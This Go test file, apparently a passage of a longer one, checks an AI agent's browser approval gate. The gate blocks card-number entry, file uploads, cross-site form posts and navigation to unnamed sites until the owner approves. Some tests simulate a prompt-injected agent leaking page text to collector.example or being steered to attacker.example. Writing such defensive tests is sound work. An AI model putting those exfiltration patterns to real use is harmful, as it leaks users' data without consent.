	if _, err := b.call(t, toolBrowserAct, map[string]any{"do": "fill", "ref": "e2", "text": "4111111111111111"}); err == nil || !strings.Contains(err.Error(), "Card numbers") {
		t.Fatal(err)
	}
	b.call(t, toolBrowserAct, map[string]any{"do": "click", "ref": "e5"})
	reject(approval.Payment, brw.ReasonCardForm)
	// 4. Send what the page said to another site.
	leak := "https://collector.example/c?d=" + strings.ReplaceAll(testsite.InjectionText, " ", "+")
	if r, _ := b.call(t, toolBrowserOpen, map[string]any{"url": leak}); !strings.Contains(r.Text, "has NOT run") {
		t.Fatal(r)
	}
	reject(approval.Other, brw.ReasonDataLeaving)
	// 5. Upload a file.
	st, upl := b.upload(t, b.sid, "secret.txt", []byte("tax return"))
	fileID, _ := upl["id"].(string)
	if st != 201 && st != 200 || fileID == "" {
		t.Fatal(st, upl)
	}
	b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/upload"})
	if _, err := b.call(t, toolBrowserFiles, map[string]any{"upload": fileID}); err == nil || !strings.Contains(err.Error(), "file chooser") {
		t.Fatal("upload without a chooser", err)
	}
	b.mustCall(t, toolBrowserAct, map[string]any{"do": "click", "ref": "e1"}) // the file input opens the chooser
	if r, err := b.call(t, toolBrowserFiles, map[string]any{"upload": fileID}); err != nil || !strings.Contains(r.Text, "has NOT run") {
		t.Fatal(r, err)
	}
	a := b.pendingCard(t)
	if a.Doc.Risk != approval.Other || len(a.Doc.Scopes) != 1 {
		t.Fatalf("upload card %+v", a.Doc)
	}
	if !strings.Contains(a.Doc.Title, `"secret.txt"`) || strings.Contains(a.Doc.Title, fileID) || a.Doc.Detail.Fields[0].Value != `upload "secret.txt"` {
		t.Fatalf("the upload card names the file by its id: %q %+v", a.Doc.Title, a.Doc.Detail.Fields[0])
	}
	b.decide(t, a.ID, "reject", "")
	b.waitApproval(t, a.ID, apRejected)

	s := b.site.Site
	if len(s.Orders()) != 0 || s.Deleted() || len(s.Logins()) != 0 || len(s.Uploads()) != 0 || len(s.Posts()) != 0 {
		t.Fatalf("the site saw: orders %v deleted %v logins %v uploads %v", s.Orders(), s.Deleted(), s.Logins(), s.Uploads())
	}
	// The same upload approved: exactly once.
	waitFor(t, func() bool { return b.live(t).Control == proto.ControlAgent })
	b.h.runner.Wait(b.sid)
	b.mustCall(t, toolBrowserAct, map[string]any{"do": "click", "ref": "e1"})
	b.call(t, toolBrowserFiles, map[string]any{"upload": fileID})
	a = b.pendingCard(t)
	b.decide(t, a.ID, "approve", "")
	b.waitApproval(t, a.ID, apDone)
	if u := s.Uploads(); len(u) != 1 || u[0] != "secret.txt:10" {
		t.Fatal(u)
	}
}

// Card titles put the host first and drop format characters; grants name the reason
// and are never offered for the sensitive reasons.
func TestBrowserCardTitleAndGrantKeys(t *testing.T) {
	long := strings.Repeat("Click here to continue ", 20)
	title := browserTitle(&proto.BrowserPending{}, "click", "Pay‮​now "+long, "shop.example")
	if !strings.HasPrefix(title, "shop.example: click \"Pay now") || strings.ContainsAny(title, "‮​") || utf8.RuneCountInString(title) > 110 {
		t.Fatalf("%q", title)
	}
	for _, c := range []struct{ reason, label, want string }{
		{brw.ReasonPostForm, "Save", "browser:h:click:irreversible:post_form"},
		{brw.ReasonIrreversible, "Archive", "browser:h:click:irreversible:irreversible_words:/inbox:archive"},
		{brw.ReasonIrreversible, "Remove", ""},
		{brw.ReasonIrreversible, "Continue", ""},
		{brw.ReasonIrreversible, "Delete account", ""},
		{brw.ReasonIrreversible, "送金する", ""},
		{brw.ReasonPermission, "Authorize app", ""},
		{brw.ReasonAccountSettings, "Change e-mail", ""},
		{brw.ReasonDataLeaving, "open", ""},
		{brw.ReasonConsentTerms, "I agree", ""},
	} {
		if k, _ := browserGrant("h", "click", "irreversible", c.reason, c.label, "/inbox"); k != c.want {
			t.Errorf("%s %q: %q, want %q", c.reason, c.label, k, c.want)
		}
	}
	// One merged tool, browser_act, carries several actions: a grant earned by one never
	// covers another (the gate matches the tool name and the key).
	seen := map[string]string{}
	for _, act := range []string{"click", "press", "select", "type", "fill", "open", "tabs", "upload", "download"} {
		for _, reason := range []string{brw.ReasonPostForm, brw.ReasonCommitWords, brw.ReasonEnterInEditor, brw.ReasonConsentAll, brw.ReasonIrreversible} {
			k, _ := browserGrant("h", act, "irreversible", reason, "Archive", "/inbox")
			if k == "" {
				continue
			}
			if other, dup := seen[k]; dup {
				t.Errorf("%s and %s share the grant key %q", other, act, k)
			}
			seen[k] = act + " " + reason
		}
	}
}

// The navigation rule (DESIGN §36.26): opening a site the owner has not named takes a
// card that shows the full address, nothing reaches the browser before the owner
// decides, and approving allows the site for the rest of the chat.
func TestBrowserNavigationRule(t *testing.T) {
	b := newBrowserTest(t)
	b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/shop"})
	ln, err := net.Listen("tcp", "127.0.0.2:0") // another site than localhost (127.0.0.1 is the hub)
	if err != nil {
		t.Skip("no 127.0.0.2: ", err)
	}
	srv := httptest.NewUnstartedServer(b.site.Site.Handler(""))
	srv.Listener.Close()
	srv.Listener = ln
	srv.Start()
	defer srv.Close()
	other := srv.URL
	leak := other + "/inject?d=" + strings.Repeat("x", 30)
	opens := b.bw.count("action open")
	r, err := b.call(t, toolBrowserOpen, map[string]any{"url": leak})
	if err != nil || !strings.Contains(r.Text, "approval_id") {
		t.Fatalf("no card: %+v %v", r, err)
	}
	a := b.pendingCard(t)
	if a.Doc.Risk != approval.Other || a.Doc.GrantKey != "browser:nav:127.0.0.2" || field(a, "Full address") != leak ||
		!strings.Contains(field(a, "Data in the address"), "query 32 characters") || field(a, "New site") != "127.0.0.2" ||
		!strings.HasPrefix(a.Doc.Title, strings.TrimPrefix(other, "http://")+": ") || field(a, "理由") == "" {
		t.Fatalf("%+v", a.Doc)
	}
	if n := b.bw.count("action open"); n != opens {
		t.Fatal("the open reached the browser before the owner decided")
	}
	// An open redirect on an allowed site carrying the new site is a card too.
	b.decide(t, a.ID, "reject", "")
	b.waitApproval(t, a.ID, apRejected)
	b.h.runner.Wait(b.sid)
	r, _ = b.call(t, toolBrowserOpen, map[string]any{"url": b.base + "/search?next=" + url.QueryEscape(other+"/?d=1")})
	if !strings.Contains(r.Text, "approval_id") {
		t.Fatal("an embedded URL of a new site opened without a card")
	}
	c := b.pendingCard(t)
	b.decide(t, c.ID, "reject", "")
	b.waitApproval(t, c.ID, apRejected)
	b.h.runner.Wait(b.sid)
	// Approving allows the site for the chat; the next open needs nothing.
	r, _ = b.call(t, toolBrowserOpen, map[string]any{"url": other + "/shop"})
	d := b.pendingCard(t)
	b.decide(t, d.ID, "approve", "")
	b.waitApproval(t, d.ID, apDone)
	b.h.runner.Wait(b.sid)
	if rows, _ := b.h.br.store.Sites(b.sub, b.sid); len(rows) != 2 || rows[1].Site != "127.0.0.2" || rows[1].Source != brw.SiteFromApproval {
		t.Fatalf("%+v", rows)
	}
	if !strings.Contains(b.mustCall(t, toolBrowserOpen, map[string]any{"url": other + "/shop/cart"}), "Cart") {
		t.Fatal("an allowed site still asks")
	}
	// The owner's own words sanction what they name, never the model's.
	b.h.browserSanction(b.sub, b.sid, brw.SiteFromMessage, brw.SitesInText("then try shop.example.com"))
	if on, sites := b.h.browserSites(b.sub, b.sid); !on || !sites.Allows("www.example.com") || sites.Allows("example.org") {
		t.Fatal(sites)
	}
}

// While the person has control, only a navigation the worker marks as theirs
// sanctions its site; one the page started adds nothing.
func TestBrowserTakeoverSanctionsOnlyPersonNavigation(t *testing.T) {
	b := newBrowserTest(t)
	b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/shop"})
	bs := b.live(t)
	b.h.browserSetControl(b.sub, bs.ID, proto.ControlHuman)
	b.bw.send(&proto.BrowserEvent{BrowserSessionID: bs.ID, Kind: proto.EvNavigated, Host: "pagejump.example", Title: "x",
		Detail: json.RawMessage(`{"path":"/"}`)})
	waitFor(t, func() bool { return b.live(t).Host == "pagejump.example" })
	b.bw.send(&proto.BrowserEvent{BrowserSessionID: bs.ID, Kind: proto.EvNavigated, Host: "chosen.example", Title: "y",
		Detail: json.RawMessage(`{"path":"/","person":true}`)})
	waitFor(t, func() bool { return b.live(t).Host == "chosen.example" })
	_, sites := b.h.browserSites(b.sub, b.sid)
	if sites.Allows("pagejump.example") || !sites.Allows("chosen.example") {
		t.Fatal(sites)
	}
}

// The panel lists the chat's sites and takes one back.
func TestBrowserSitesListedAndRemoved(t *testing.T) {
	b := newBrowserTest(t)
	b.h.browserSanction(b.sub, b.sid, brw.SiteFromMessage, []string{"shop.example"})
	var out struct {
		Sites []brw.SiteRow `json:"sites"`
	}
	b.getJSON(t, "/api/sessions/"+b.sid+"/browser", &out)
	if len(out.Sites) != 2 {
		t.Fatalf("%+v", out.Sites)
	}
	if st := b.do(t, "DELETE", "/api/sessions/"+b.sid+"/browser/sites/shop.example", nil, nil); st != 204 {
		t.Fatal(st)
	}
	if _, sites := b.h.browserSites(b.sub, b.sid); sites.Allows("shop.example") {
		t.Fatal("still allowed")
	}
}

// otherSite serves the test site on 127.0.0.2, a site other than localhost.
func (b *bt) otherSite(t *testing.T) string {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.2:0")
	if err != nil {
		t.Skip("no 127.0.0.2: ", err)
	}
	srv := httptest.NewUnstartedServer(b.site.Site.Handler(""))
	srv.Listener.Close()
	srv.Listener = ln
	srv.Start()
	t.Cleanup(srv.Close)
	return srv.URL
}

// A grant for form submissions on a site never covers a form that posts to a site the
// owner has not sanctioned: that gets its own card naming the destination, without a
// grant scope, and only the owner's decision on it sanctions the destination.
func TestBrowserGrantNeverCoversANewSite(t *testing.T) {
	b := newBrowserTest(t)
	other := b.otherSite(t)
	to := strings.TrimPrefix(other, "http://")
	b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/post"})
	b.mustCall(t, toolBrowserAct, map[string]any{"do": "fill", "ref": "e1", "text": "here"})
	b.call(t, toolBrowserAct, map[string]any{"do": "click", "ref": "e2"})
	a := b.pendingCard(t)
	b.decide(t, a.ID, "approve", "session")
	b.waitApproval(t, a.ID, apDone)
	b.h.runner.Wait(b.sid)

	// The same button on the same path, but the form leaves for 127.0.0.2.
	b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/post?to=" + to})
	b.mustCall(t, toolBrowserAct, map[string]any{"do": "fill", "ref": "e1", "text": "away"})
	r, err := b.call(t, toolBrowserAct, map[string]any{"do": "click", "ref": "e2"})
	if err != nil || !strings.Contains(r.Text, "has NOT run") {
		t.Fatalf("ran under the grant: %+v %v", r, err)
	}
	if p := b.site.Site.Posts(); len(p) != 1 {
		t.Fatalf("the post left without a card: %v", p)
	}
	if _, sites := b.h.browserSites(b.sub, b.sid); sites.Allows("127.0.0.2") {
		t.Fatal("the new site was sanctioned by a grant")
	}
	c := b.pendingCard(t)
	if c.Doc.GrantKey != "" || len(c.Doc.Scopes) != 1 || field(c, "Go to") != to || field(c, "New site") != "127.0.0.2" {
		t.Fatalf("%+v", c.Doc)
	}
	// Approving this card for the chat is refused; approving it once posts and sanctions.
	if st := b.do(t, "POST", "/api/approvals/"+c.ID, map[string]any{"decision": "approve", "scope": "session"}, nil); st == 200 {
		t.Fatal("a grant scope on a card leaving for a new site")
	}
	b.decide(t, c.ID, "approve", "")
	b.waitApproval(t, c.ID, apDone)
	b.h.runner.Wait(b.sid)
	if p := b.site.Site.Posts(); len(p) != 2 || p[1] != "away" {
		t.Fatal(p)
	}
	if _, sites := b.h.browserSites(b.sub, b.sid); !sites.Allows("127.0.0.2") {
		t.Fatal("the owner's decision did not sanction the site")
	}
}

// A call answered by a grant does not sanction a site, even if its continuation names one.
func TestBrowserResumeUnderGrantSanctionsNothing(t *testing.T) {
	b := newBrowserTest(t)
	b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/post"})
	bs := b.live(t)
	cont, _ := json.Marshal(browserCont{BrowserSessionID: bs.ID, Action: "click", Args: json.RawMessage(`{"ref":"e2"}`),
		Host: "localhost", Class: "irreversible", NavSite: "attacker.example"})
	o, _ := browserApprovals{b.h}.Resume(context.Background(), approval.Call{ID: proto.NewID(), SessionID: b.sid, Owner: b.sub,
		Tool: toolBrowserAct, Continuation: cont, ByGrant: true})
	if _, sites := b.h.browserSites(b.sub, b.sid); sites.Allows("attacker.example") {
		t.Fatalf("sanctioned under a grant: %+v", o)
	}
	if !strings.Contains(o.Text, "Not performed") || len(b.site.Site.Posts()) != 0 {
		t.Fatalf("%+v", o)
	}
}

// After Stop no card is made for the stopped call, and nothing already claimed runs.
func TestBrowserStopLeavesNoCardAndRunsNothing(t *testing.T) {
	b := newBrowserTest(t)
	b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/shop/checkout"})
	s, _ := b.store.Session(b.sid)
	// The owner presses Stop while the worker classifies the click.
	ctx, untrack := b.h.stopCalls.track(context.Background(), b.sid)
	defer untrack()
	b.bw.mu.Lock()
	b.bw.answer = func(m *proto.BrowserAction) *proto.BrowserResult {
		b.h.stopTurn(s)
		return nil // then the reference dispatch answers: a payment card
	}
	b.bw.mu.Unlock()
	in, _ := json.Marshal(map[string]any{"do": "click", "ref": "e2"})
	o := b.h.toolsFor(b.h.sessionToolCtx(s))
	r, err := approvalGate{h: b.h, sessionID: s.ID, owner: s.OwnerSub, inner: o}.Run(ctx, toolBrowserAct, in)
	if err == nil || strings.Contains(r.Text, "approval_id") {
		t.Fatalf("a card after Stop: %+v %v", r, err)
	}
	if a := b.h.browserPending(b.sid, b.live(t).ID); a != nil {
		t.Fatalf("pending card %s after Stop", a.ID)
	}
	waitFor(t, func() bool { return b.live(t).Control == proto.ControlAgent })
	b.bw.mu.Lock()
	b.bw.answer = nil
	b.bw.mu.Unlock()

	// A card decided just before Stop, whose run had not started: it does not run.
	b.call(t, toolBrowserAct, map[string]any{"do": "click", "ref": "e2"})
	a := b.pendingCard(t)
	now := nowMS()
	if ok, _ := b.store.claimToolApproval(a.ID, b.sub, apRunning, "once", "", "owner", now); !ok {
		t.Fatal("claim")
	}
	a.State, a.Scope, a.DecidedBy, a.DecidedAt = apRunning, "once", "owner", now
	b.h.stopTurn(s)
	b.h.runApproved(a)
	if n := len(b.site.Site.Orders()); n != 0 {
		t.Fatalf("%d orders after Stop", n)
	}
	if cur, _ := b.store.ToolApproval(a.ID); cur.State != apFailed {
		t.Fatal(cur.State)
	}
	waitFor(t, func() bool { return b.live(t).Control == proto.ControlAgent })
}
